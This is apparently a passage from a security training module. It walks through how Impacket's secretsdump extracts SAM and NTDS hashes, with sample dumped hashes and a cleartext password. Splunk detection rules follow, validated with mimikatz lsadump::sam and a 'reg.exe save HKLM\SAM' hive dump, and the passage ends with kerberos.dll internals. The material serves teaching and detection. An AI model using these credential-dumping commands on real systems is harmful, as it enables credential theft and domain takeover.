dpapi_userkey:0xa9d780681ebaf9d98dc22d1e1dec25379fc5c309
[*] NL$KM
 0000   19 D3 69 2C 1E 06 B2 CC  EF 6D DB DC 89 18 57 40   ..i,.....m....W@
 0010   19 38 78 90 A4 E8 52 8E  F0 05 71 DF 6B DA 34 DB   .8x...R...q.k.4.
 0020   19 A8 A1 36 0D DF 90 FB  BF 53 9E 52 3E 50 5E 0C   ...6.....S.R>P^.
 0030   1D F3 66 42 63 9A F3 11  5F 8A 04 91 46 50 A2 E1   ..fBc..._...FP..
NL$KM:19d3692c1e06b2ccef6ddbdc8918574019387890a4e8528ef00571df6bda34db19a8a1360ddf90fbbf539e523e505e0c1df36642639af3115f8a04914650a2e1
[*] _SC_Splunkd
CORP\Administrator:Passw0rd!
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6474157101c746c426f6a9f60051afb8:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:a85981a4ba073ed96cdbffc91e016c5c:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:e626b54a5ba374d4df883decb8c6386778c3eb1a762d7d95094eecac139ef508
Administrator:aes128-cts-hmac-sha1-96:0f63d69509ae1bb91f7e7aa44d65d6c4
Administrator:des-cbc-md5:6243bfc7198c0804
krbtgt:aes256-cts-hmac-sha1-96:520f18f099c02f75cb6ffc7e1b87b63d90f5a24df9472b77a7801dd3cb6192fa
krbtgt:aes128-cts-hmac-sha1-96:db9070f73a1e84692cd84b203bf58444
krbtgt:des-cbc-md5:5102cecb1ccd5898
DC01$:aes256-cts-hmac-sha1-96:b7b0705d2a175cc7acefd6d043bbbd8b8bbbb6e0b44f389997b0d59610b560b9
DC01$:aes128-cts-hmac-sha1-96:d4f4fd493b5d6e26b90406a95e57fd28
DC01$:des-cbc-md5:0410766bbf57da07
[*] Cleaning up...
```

To understand how `secretsdump.py` works internally, we can start from the [main](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L387) function. `main` processes CLI arguments, then instantiates [DumpSecrets](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L76) to set up the required state. Finally, it calls [DumpSecrets.dump](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L176) to perform the extraction.

```python
# <SNIP>

dumper = DumpSecrets(remoteName, username, password, domain, options)
try:
	dumper.dump()
except Exception as e:
	if logging.getLogger().level == logging.DEBUG:
		import traceback
		traceback.print_exc()
	logging.error(e)
```

The [dump](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L176) method first checks whether the local mode is enabled, which indicates that it should derive the system key from a dumped `SYSTEM` hive. Otherwise, it attempts an SMB connection to the target using [self.connect()](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L128). If an LDAP filter is provided, it can also query user information through LDAP using that filter.

```python
    def dump(self):
        try:
            # Almost like LOCAL but create (and deletes it after finishing) a Shadow Snapshot at target and download SAM, SYSTEM and SECURITY from the SS. No Code Execution.
            # If specified, NTDS will be also downloaded and parsed (no code execution needed, in contrast to vssadmin method). Use it when targeting a DC.
            # Then, parse locally
            if self.__remoteSSWMI:
                self.__isRemote = False
                self.__useVSSMethod = True
                try:
                    self.connect()
                except Exception as e:
                    if os.getenv('KRB5CCNAME') is not None and self.__doKerberos is True:
                        # SMBConnection failed. That might be because there was no way to log into the
                        # target system. We just have a last resort. Hope we have tickets cached and that they
                        # will work
                        logging.debug('SMBConnection didn\'t work, hoping Kerberos will help (%s)' % str(e))
                        pass
                    else:
                        raise

                self.__remoteOps = RemoteOperations(self.__smbConnection, self.__doKerberos, self.__kdcHost,
                                                    self.__ldapConnection)
                self.__remoteOps.setExecMethod(self.__options.exec_method)
                sam_path, system_path, security_path, *ntds_path = self.__remoteOps.createSSandDownloadWMI(self.__remoteSSMethodWMIRemoteVolume,
                                                                                                           self.__remoteSSMethodWMIDownloadPath, self.__remoteSSWMINTDS)
	# <SNIP>
```

Next, `dump` initializes [`RemoteOperations` in `self.__remoteOps`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L196), which provides remote interaction capabilities over [DCERPC](https://wiki.wireshark.org/DCE/RPC) and [SCMR](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97). The chosen execution strategy is set through `setExecMethod`, which can use `smbexec` (default), `wmiexec`, or `mmcexec`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            <code><a href="https://wiki.wireshark.org/DCE/RPC">DCERPC</a></code> is the generic RPC framework used by Windows to expose remote management
            interfaces, allowing a client to invoke functions on a remote service over common transports such as SMB named pipes.
            In this section, examples of DCERPC-carried interfaces include
            <code><a href="https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97">SCMR</a></code>
            for service control, such as querying or enabling RemoteRegistry;
            <code><a href="https://wiki.wireshark.org/WINREG">WINREG</a></code>
            for remote registry access used to read SYSTEM and SAM material;
            and <code><a href="https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/">DRSUAPI</a></code>
            for Active Directory replication calls used to retrieve NTDS secrets through DCSync-style requests.
        </p>
    </div>
</div>

```python
# <SNIP>

self.__remoteOps = RemoteOperations(self.__smbConnection, self.__doKerberos, self.__kdcHost,
									self.__ldapConnection)
self.__remoteOps.setExecMethod(self.__options.exec_method)
sam_path, system_path, security_path, *ntds_path = self.__remoteOps.createSSandDownloadWMI(self.__remoteSSMethodWMIRemoteVolume,
																							self.__remoteSSMethodWMIDownloadPath, self.__remoteSSWMINTDS)
self.__samHive = sam_path
self.__systemHive = system_path
self.__securityHive = security_path
self.__ntdsFile = ntds_path[0] if ntds_path else None

# <SNIP>
```

After the remote context is prepared, secretsdump calls [enableRegistry](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/reg.py#L118). This routine connects to [svcctl](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/15fcdce1-424a-4c99-9965-629f2cd53126), checks the status of the `RemoteRegistry` service, and enables it when needed using the `hRChangeServiceConfigW` RPC call (a wrapper around [ChangeServiceConfigW](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-changeserviceconfigw)). It then establishes remote registry access using the [WINREG](https://wiki.wireshark.org/WINREG) protocol.

```python
def enableRegistry(self):
	self.__connectSvcCtl()
	self.__checkServiceStatus()
	self.__connectWinReg()
```

With a RemoteRegistry connection available, secretsdump attempts to derive the system key (boot key) using [`self.__remoteOps.getBootKey`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L252).

```python
# <SNIP>

self.__remoteOps = RemoteOperations(self.__smbConnection, self.__doKerberos, self.__kdcHost, self.__ldapConnection)
				self.__remoteOps.setExecMethod(self.__options.exec_method)
				if self.__justDC is False and self.__justDCNTLM is False and self.__useKeyListMethod is False or self.__useVSSMethod is True:
					self.__remoteOps.enableRegistry()
					bootKey = self.__remoteOps.getBootKey()
					# Let's check whether target system stores LM Hashes
					self.__noLMHash = self.__remoteOps.checkNoLMHashPolicy()

# <SNIP>
```

Under the hood, [getBootKey](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L928) opens the `LocalMachine` registry, reads the `JD`, `Skew1`, `GBG`, and `Data` values from `SYSTEM\CurrentControlSet\Control\Lsa`, and then applies the required transformations to compute the boot key.

```python
def getBootKey(self):
	bootKey = b''
	ans = rrp.hOpenLocalMachine(self.__rrp)
	self.__regHandle = ans['phKey']
	for key in ['JD','Skew1','GBG','Data']:
		LOG.debug('Retrieving class info for %s'% key)
		ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SYSTEM\\CurrentControlSet\\Control\\Lsa\\%s' % key)
		keyHandle = ans['phkResult']
		ans = rrp.hBaseRegQueryInfoKey(self.__rrp,keyHandle)
		bootKey = bootKey + b(ans['lpClassOut'][:-1])
		rrp.hBaseRegCloseKey(self.__rrp, keyHandle)

	transforms = [ 8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7 ]

	bootKey = unhexlify(bootKey)

	for i in range(len(bootKey)):
		self.__bootKey += bootKey[transforms[i]:transforms[i]+1]

	LOG.info('Target system bootKey: 0x%s' % hexlify(self.__bootKey).decode('utf-8'))

	return self.__bootKey
```

Once the boot key is computed, secretsdump determines whether it should use a locally provided `SAM` hive, or, if operating remotely, [dump the `SAM` hive into a temporary file](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py#L274-L286) and work from that handle on the target.

```python
# <SNIP>
                
if self.__justDC is False and self.__justDCNTLM is False and self.__canProcessSAMLSA:
	if not self.__skipSam:
		try:
			if self.__isRemote is True:
				SAMFileName = self.__remoteOps.saveSAM()
			else:
				SAMFileName = self.__samHive
			self.__SAMHashes = SAMHashes(SAMFileName, bootKey, isRemote=self.__isRemote,history=self.__history, printUserStatus=self.__printUserStatus)
			self.__SAMHashes.dump()
			if self.__outputFileName is not None:
				self.__SAMHashes.export(self.__outputFileName)
		except Exception as e:
			logging.error('SAM hashes extraction failed: %s' % str(e))

# <SNIP>
```

At this stage, secretsdump creates a [SAMHashes](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L281) instance from the chosen `SAM` source (local or remote dump) and the boot key, then calls [`self.__SAMHashes.dump`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L282) to extract the hashes.

```python
# <SNIP>

self.__SAMHashes = SAMHashes(SAMFileName, bootKey, isRemote=self.__isRemote,history=self.__history, printUserStatus=self.__printUserStatus)
self.__SAMHashes.dump()
if self.__outputFileName is not None:
	self.__SAMHashes.export(self.__outputFileName)

# <SNIP>
```

To decrypt SAM hashes, secretsdump first calls [getHBootKey()](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/regsecrets.py#L531) to recover the SAM key, which is then used to decrypt individual password hashes.

```python
def dump(self):
	NTPASSWORD = b"NTPASSWORD\0"
	LMPASSWORD = b"LMPASSWORD\0"

	LOG.info('Dumping local SAM hashes (uid:rid:lmhash:nthash)')
	self.getHBootKey()
	self.__historyItems = []
```

After the SAM key is obtained, secretsdump [enumerates user RIDs](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L1863-L1898) under `SAM\Domains\Account\Users` and reads each user’s `"V"` value, which contains the data needed to reconstruct and decrypt the LM and NT hashes.

```python
# <SNIP>

# Iterate through RIDs
for rid in rids:
	userAccount = USER_ACCOUNT_V(self.getValue(ntpath.join(usersKey,rid,'V'))[1])
	_rid = rid
	rid = int(rid,16)

	V = userAccount['Data']

	userName = V[userAccount['NameOffset']:userAccount['NameOffset']+userAccount['NameLength']].decode('utf-16le')

	# Check for requested user
	if(userName.casefold() == user.casefold()):
		LOG.debug('Located rid for "%s": %d' % (user, rid))
	else:
		continue

	# User has no hash data
	if userAccount['NTHashLength'] == 0:
		logging.error('SAM hashes change for user %s failed. The account doesn\'t have hash information.' % userName)
		return
	
	# Retrieve old hashes to parse hash parameters and display values before the change
	encNTHash = b''
	if V[userAccount['NTHashOffset']:][2:3] == b'\x01':
		# Old Style hashes
		newStyle = False
		if userAccount['LMHashLength'] == 20:
			encLMHash = SAM_HASH(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
		if userAccount['NTHashLength'] == 20:
			encNTHash = SAM_HASH(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])
	else:
		# New Style hashes
		newStyle = True
		if userAccount['LMHashLength'] == 24:
			encLMHash = SAM_HASH_AES(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
		encNTHash = SAM_HASH_AES(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])

# <SNIP>
```

Finally, secretsdump uses [`self.__decryptHash`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/regsecrets.py#L398) to [decrypt the stored password hashes](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/regsecrets.py#L576-L581) and format them into the familiar `user:rid:lm:nt` output.

```python
# <SNIP>

LOG.debug('NewStyle hashes is: %s' % newStyle)
if userAccount['LMHashLength'] >= 20:
	lmHash = self.__decryptHash(rid, encLMHash, LMPASSWORD, newStyle)
else:
	lmHash = b''

if encNTHash != b'':
	ntHash = self.__decryptHash(rid, encNTHash, NTPASSWORD, newStyle)
else:
	ntHash = b''

if lmHash == b'':
	lmHash = ntlm.LMOWFv1('','')
if ntHash == b'':
	ntHash = ntlm.NTOWFv1('','')

answer =  "%s:%d:%s:%s:::" % (userName, rid, hexlify(lmHash).decode('utf-8'), hexlify(ntHash).decode('utf-8'))

# <SNIP>
```

---
## SAM Attacks Detection

<u>Inside the test VM, the compiled sample program and tooling can be found here:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.</p>
    </div>
</div>

---
A small set of Windows Security log events can provide useful telemetry for detecting registry-based credential access. These events can be enabled through [**Advanced Audit Policy Configuration**](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn452415(v=ws.11)), together with appropriate SACL configuration on the relevant objects.

<div style="text-align: center;">
<h3>Event 4656: A handle to an object was requested</h3><br>
  ![](images/module-342-016.png)
</div><br>

<div style="text-align: center;">
<h3>Event 4663: An attempt was made to access an object</h3><br>
  ![](images/module-342-015.png)
</div><br>

<div style="text-align: center;">
<h3>Event 4661: A handle to an object was requested</h3><br>
  ![](images/module-342-014.png)
</div><br>

Because `ACADEMY-CREDACCESS1` is a Domain Controller, the required audit settings must be configured through the GPO applied to Domain Controllers, not locally with `auditpol`, otherwise they will be overwritten during Group Policy refresh. In the relevant GPO, which is usually the **Default Domain Controllers Policy**, configure the required subcategory settings under **Computer Configuration** -> **Policies** -> **Windows Settings** -> **Security Settings** -> **Advanced Audit Policy Configuration** -> **Audit Policies** -> **Object Access**, then set **Audit Registry**, **Audit SAM**, and **Audit Handle Manipulation** to **Success and Failure** as required.

![](images/module-342-013.png)

In addition, the **Audit: Force audit policy subcategory settings (Windows Vista or later) to override audit policy category settings** policy must be set to **Enabled** under **Computer Configuration** -> **Policies** -> **Windows Settings** -> **Security Settings** -> **Local Policies** -> **Security Options**. Otherwise, inherited legacy audit policy settings may silently override or bypass the advanced audit policy configuration.

![](images/module-342-012.png)

After that, run `gpupdate /force`. `auditpol` should then return the following output:

```shell
C:\> auditpol /get /category:"Object Access"
System audit policy
Category/Subcategory                      Setting
Object Access
  File System                             No Auditing
  Registry                                Success and Failure
  Kernel Object                           Success and Failure
  SAM                                     No Auditing
  Certification Services                  No Auditing
  Application Generated                   No Auditing
  Handle Manipulation                     Success and Failure
  File Share                              No Auditing
  Filtering Platform Packet Drop          No Auditing
  Filtering Platform Connection           No Auditing
  Other Object Access Events              No Auditing
  Detailed File Share                     No Auditing
  Removable Storage                       No Auditing
  Central Policy Staging                  No Auditing
```

### SAM and SYSTEM LSA Registry Access Detection

After enabling event logging with `auditpol`, we can use `Splunk` to build search queries that detect attacks targeting the `SAM`.

The following detection rule targets Windows Security auditing events related to access (and potential modification activity) against the SAM hive and the LSA-related keys used for system key retrieval. It is built around EventCode [4656](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4656), which records requests for handles to protected objects.

```spl
index=main source="WinEventLog:Security" EventCode=4656 TaskCategory=Registry (Object_Name="\\REGISTRY\\MACHINE\\SAM*" OR (Object_Name="\\REGISTRY\\MACHINE\\SYSTEM\\*ControlSet*\\Lsa*" AND Object_Name IN ("*Data*","*Skew1*","*JD*","*GBG*")))
| table _time, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name, Privileges_Used_for_Access_Check
```

![](images/module-342-017.png)

You can validate this detection by running `mimikatz` with the `lsadump::sam` technique to generate the corresponding audit events:

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>whoami
nt authority\system

C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # lsadump::sam
Domain : DC01
SysKey : e1506c987358acb070a8381b09ec0ec4
Local SID : S-1-5-21-1024661597-1383920694-2046359202

SAMKey : 8b6769117b9d454ebb86cdedb4c5e942

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: d15d957e970f5f1eca429ab1aab5f04d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
```

### SAM and SYSTEM Registry Hive Dump using `reg.exe`

This Splunk query is intended to catch cases where `reg.exe` is used to save or export registry hives, specifically when `SAM` and `SYSTEM` are referenced in the command line.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 OriginalFileName=reg.exe CommandLine IN ("*save*","*export*") AND CommandLine IN ("*SAM*","*SYSTEM*")
| table _time, ComputerName, User, CommandLine, ParentCommandLine
```

![](images/module-342-018.png)

To generate test data for this rule, you can run `reg.exe` to save the `HKLM\SAM` hive and observe the resulting Sysmon process creation event:

```shell
C:\Program Files\Splunk>reg.exe save HKLM\SAM sam_dump.bin

The operation completed successfully.
```


# Kerberos Internals - Part 1
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>


<u>On the test VM, you can find the compiled sample program and tools at the following locations:</u>

- **kerberos.dll.i64**: `C:\Users\Administrator\Desktop\Reversing\kerberos.dll.i64`
- **RemoteUserLogon.pcap**: `C:\Users\Administrator\Desktop\PCAP\RemoteUserLogon.pcap`

---

Kerberos authentication uses **tickets** to access resources in **Active Directory**. The **Key Distribution Center (KDC)** is the core component of Kerberos and serves two main roles: the **Authentication Server (AS)** and the **Ticket Granting Server (TGS)**. The Authentication Server validates users and issues the initial **Ticket Granting Ticket (TGT)**, while the Ticket Granting Server issues **service tickets (TGS tickets)** that grant access to specific services.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The HTB Academy <a href="https://academy.hackthebox.com/course/preview/kerberos-attacks">"Kerberos Attacks"</a> module provides an in-depth exploration of Kerberos attack techniques.</code>.</p>
    </div>
</div>

![](images/module-342-021.png)

When the Kerberos authentication package is used, `lsasrv` loads `kerberos.dll` and calls `LsaApLogonUserEx3`. Later, by looking at `LsaApLogonUserEx3` internals, we will see that it uses `KerbGetTicketGrantingTicket` to request a TGT from the KDC. `KerbGetTicketGrantingTicket` sends an **AS-REQ** to the KDC over sockets. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>LsaApLogonUserEx3</code> is Kerberos’s implementation of the logon entry point, namely the <code><a href="https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_logon_user_ex">LSA_AP_LOGON_USER_EX</a></code> callback for this authentication package. It is invoked by the LSA when a client calls LsaLogonUser and the target authentication package is <code>kerberos.dll</code>.</p>
    </div>
</div>

<br>

By default, the AS-REQ includes **pre-authentication data**, typically a timestamp encrypted with a key derived from the password hash that the user provides during logon.

![](images/module-342-020.png)

After the KDC receives the AS-REQ, it calls the `KdcGetTicket` callback implemented by the KDC service (`kdcsvc.dll`). `KdcGetTicket` validates the request type and routes it to the appropriate handler. For an AS request, the corresponding handler is `I_GetASTicket`.

`I_GetASTicket` validates the pre-authentication data and attempts to decrypt the supplied timestamp using a key derived from the user's password hash. In Active Directory, user account data and password hashes are stored in the AD database (`NTDS.dit`). If the hash derived from the user's supplied credentials matches the hash stored in `NTDS.dit`, the KDC can decrypt the timestamp and will issue a TGT. The TGT is encrypted with the KDC master key, which is derived from the `krbtgt` account hash.

The KDC also generates a logon session key so the client can request additional service tickets later without resubmitting the user's credentials. The KDC embeds one copy of this session key inside the TGT and returns the TGT plus a second copy of the session key, encrypted with the user's password-derived key, all within the AS-REP response.

![](images/module-342-019.png)

---
## `kerberos.dll` - `LsaApLogonUserEx3` Internals

`LsaApLogonUserEx3` is implemented in `kerberos.dll`, which is loaded by the Local Security Authority Subsystem Service (LSASS) as the Kerberos Security Support Provider (SSP) authentication package. This function is a thin dispatch wrapper at the LSA authentication package boundary. When the LSA calls into the Kerberos package to authenticate a user, execution enters through this function first. Its only job is to forward the call to `KerbILogonUserEx3`.

`KerbILogonUserEx3` is the primary Kerberos authentication routine inside `kerberos.dll`. It processes a user logon request end-to-end. Given a credential set, such as a password, a smart card certificate, a Windows Hello NGC key, or a FIDO2 token, it validates the credential format, creates a new Kerberos logon session, performs the initial AS exchange with the KDC to obtain a Ticket Granting Ticket (TGT), and then builds the token and profile information required by the LSA to complete the logon and create the user session. This is the function that converts raw credential material provided by the caller into a fully authenticated Kerberos identity backed by a valid TGT.

After loading `kerberos.dll.i64` in IDA, we can examine what occurs when `LsaApLogonUserEx3` is called. `LsaApLogonUserEx3` is essentially just a wrapper around `KerbILogonUserEx3`.

```cpp
__int64 __fastcall LsaApLogonUserEx3(
        void **a1,
        __int64 logonType,
        WCHAR *a3,
        struct _FIDO_CACHE_BLOB *pFidoCacheBlob,
        unsigned int submitBufferSize,
        RTL_SRWLOCK *rtlSrwLock,
        struct _KERB_INTERACTIVE_PROFILE **a7,
        unsigned int *a8,
        LUID *a9,
        NTSTATUS *pSubStatus,
        enum _LSA_TOKEN_INFORMATION_TYPE *pTokenInfoType,
        void **a12,
        _QWORD *a13,
        _QWORD *a14,
        struct _UNICODE_STRING **a15,
        struct _SECPKG_PRIMARY_CRED *pPrimaryCredentials,
        struct _SECPKG_SUPPLEMENTAL_CRED_ARRAY **ppSupplementalCredentials)
{
  return KerbILogonUserEx3(
           a1,
           (enum _SECURITY_LOGON_TYPE)logonType,
           a3,
           pFidoCacheBlob,
           submitBufferSize,
           rtlSrwLock,
           1,
           a7,
           a8,
           a9,
           pSubStatus,
           pTokenInfoType,
           a12,
           a13,
           a14,
           a15,
           pPrimaryCredentials,
           ppSupplementalCredentials);
}
```

`KerbILogonUserEx3` starts by checking whether the Kerberos package has been initialized. If `KerbGlobalInitialized` is false, it returns `STATUS_INVALID_SERVER_STATE`.

```cpp
__int64 __fastcall KerbILogonUserEx3(
        void **a1,
        enum _SECURITY_LOGON_TYPE a2,
        WCHAR *a3,
        struct _FIDO_CACHE_BLOB *a4,
        unsigned int a5,
        RTL_SRWLOCK *a6,
        int a7,
        struct _KERB_INTERACTIVE_PROFILE **a8,
        unsigned int *a9,
        LUID *a10,
        NTSTATUS *a11,
        enum _LSA_TOKEN_INFORMATION_TYPE *a12,
        void **a13,
        _QWORD *a14,
        _QWORD *a15,
        struct _UNICODE_STRING **a16,
        struct _SECPKG_PRIMARY_CRED *a17,
        struct _SECPKG_SUPPLEMENTAL_CRED_ARRAY **a18)
{

// <SNIP>

  if ( !KerbGlobalInitialized )
  {
    v25 = v293;
    status = 0xC00000DC;  // STATUS_INVALID_SERVER_STATE
    goto LABEL_136;
  }

// <SNIP>
```

Once initialization is confirmed, the code reads the global role (`KerbGlobalRole`) under a shared acquire of `KerberosGlobalResource`, stores it in both `v26` and `v302`, then releases the lock.

`v26` is the value used for branching throughout the rest of the function. When it is non-zero, it indicates a DC/KDC role context. In that case, the code suppresses the `v327` ticket cache output pointer that is passed to `KerbGetTicketGrantingTicket`, and it also triggers a downstream `KerbGetServiceTicketEx` call after a successful TGT acquisition.

When the machine is a Domain Controller (`v26 != 0`), two downstream behaviors change in the decompilation. First, the ticket cache output pointer passed to the TGT acquisition routines is set to `NULL` instead of `&v327`, which means the obtained TGT is not stored in the local session cache as it would be on a workstation. Second, after a successful TGT acquisition, the function performs an additional step that non-DC machines skip: it resolves the machine's own KDC service name and domain, then calls `KerbGetServiceTicketEx` to obtain a service ticket to the machine itself, storing the result in `v312`.

On a workstation, `v26` is zero, both branches are skipped, and `v327` is used normally as the TGT cache output.

```cpp
// <SNIP>

RtlAcquireResourceShared(&KerberosGlobalResource, 1u);
v26 = KerbGlobalRole;
v302 = KerbGlobalRole;
RtlReleaseResource(&KerberosGlobalResource);

// <SNIP>
```

The function then validates the logon type and the minimum submit buffer size. This matters for TGT acquisition because the Kerberos package supports multiple submit-buffer formats, and it must not trust offsets or pointers unless the caller-provided blob is internally consistent. If these checks were weak, later code that converts NGC or FIDO blobs, or unpacks passwords, could interpret attacker-controlled offsets and either crash `lsass.exe` or read arbitrary memory.

```cpp
// <SNIP>

if ( v293 < Interactive || v293 > Service && v293 != NetworkCleartext && (unsigned int)(v293 - 0xA) > 1 )
{
  status = 0xC000010B;  // STATUS_INVALID_LOGON_TYPE
  goto LABEL_136;
}

if ( a5 < 4 )
{
  v25 = v293;
  status = 0xC000000D;  // STATUS_INVALID_PARAMETER
  goto LABEL_136;
}

// <SNIP>
```

At this point, the function distinguishes between classic Kerberos logon buffers and the modern SSPI identity container, `SEC_WINNT_AUTH_IDENTITY_VERSION_2` (value `0x201`). This structure is a generic envelope that can carry multiple authentication mechanisms.

From a security and TGT bootstrap perspective, this means a TGT can be obtained not only from a password but also from key-based flows such as Windows Hello (NGC) and FIDO2. Those paths require converting the identity envelope into a Kerberos-consumable form. When the first `DWORD` of the submit buffer equals `0x201`, the function computes the address of the embedded auth data block by adding the offset stored at header word 7 and stores the resulting pointer in `pAuthDataBlock` for subsequent type-tag inspection.

```cpp
// <SNIP>

if ( *(_DWORD *)v309 == 0x201 )  // SEC_WINNT_AUTH_IDENTITY_VERSION_2
{
  pAuthDataBlock = (char *)v309 + *((unsigned int *)v309 + 7);
  
  // <SNIP>
}
// <SNIP>
```

Inside the `SEC_WINNT_AUTH_IDENTITY_VERSION_2` path, the code compares the embedded auth data type against two known GUIDs:

- NGC (Next Generation Credentials): [Windows Hello for Business](https://learn.microsoft.com/en-us/windows/security/identity-protection/hello-for-business/) material, typically TPM-backed keys used to prove possession rather than transmitting a reusable password.

- FIDO: [FIDO2/WebAuthn](https://en.wikipedia.org/wiki/WebAuthn) credential material (security key or platform authenticator), also possession-based.

The NGC check compares a full 16-byte GUID at `pAuthDataBlock + 4` against `SEC_WINNT_AUTH_DATA_TYPE_NGC`. The FIDO check compares the first 8 bytes at `pAuthDataBlock + 4` against `SEC_WINNT_AUTH_DATA_TYPE_FIDO` and also verifies a second 8-byte constant (`0x5C13C6660F46C583`) at `pAuthDataBlock + 0xC` as a subtype discriminator. If neither tag matches, the function returns `STATUS_INVALID_PARAMETER_3` immediately, which prevents the code from attempting to use an unknown credential layout for TGT acquisition.

```cpp
// <SNIP>

if ( SEC_WINNT_AUTH_DATA_TYPE_NGC != *(_OWORD *)(pAuthDataBlock + 4) )
{
  if ( SEC_WINNT_AUTH_DATA_TYPE_FIDO != *(_QWORD *)(pAuthDataBlock + 4) ||
       *(_QWORD *)(pAuthDataBlock + 0xC) != 0x5C13C6660F46C583i64 )
  {
    status = 0xC0000003;  // STATUS_INVALID_INFO_CLASS
    goto LABEL_136;
  }

// <SNIP>
```

In the FIDO branch, the function calls `KerbFindAsRepCred` to locate an AS-REP credential stored in the surrogate logon context (`pSurrogateLogonContext`). Conceptually, this provides the bridge material required for Kerberos to obtain a TGT without a password: the initial AS exchange (AS-REQ/AS-REP) can be completed using alternate pre-auth proof plus cached credential metadata.

If the AS-REP credential is missing, the function fails with the SSPI error `0x80090311` (`SEC_E_NO_AUTHENTICATING_AUTHORITY`) because it cannot complete the initial Kerberos authentication stage without pre-established AS-REP material.

```cpp
pAsRepCredential = KerbFindAsRepCred(pSurrogateLogonContext);
pAsRepCred = pAsRepCredential;
if ( !pAsRepCredential )
{
  status = 0x80090311;  // SEC_E_NO_AUTHENTICATING_AUTHORITY
  goto LABEL_136;
}
```

When `pAsRepCredential` is present (FIDO path), the code allocates a new logon LUID and creates a Kerberos logon session via `KerbCreateLogonSession`. The `v47` flag passed to session creation is set to `0x8000000` when `v41 == 1` (the initial FIDO variant) and to zero otherwise.

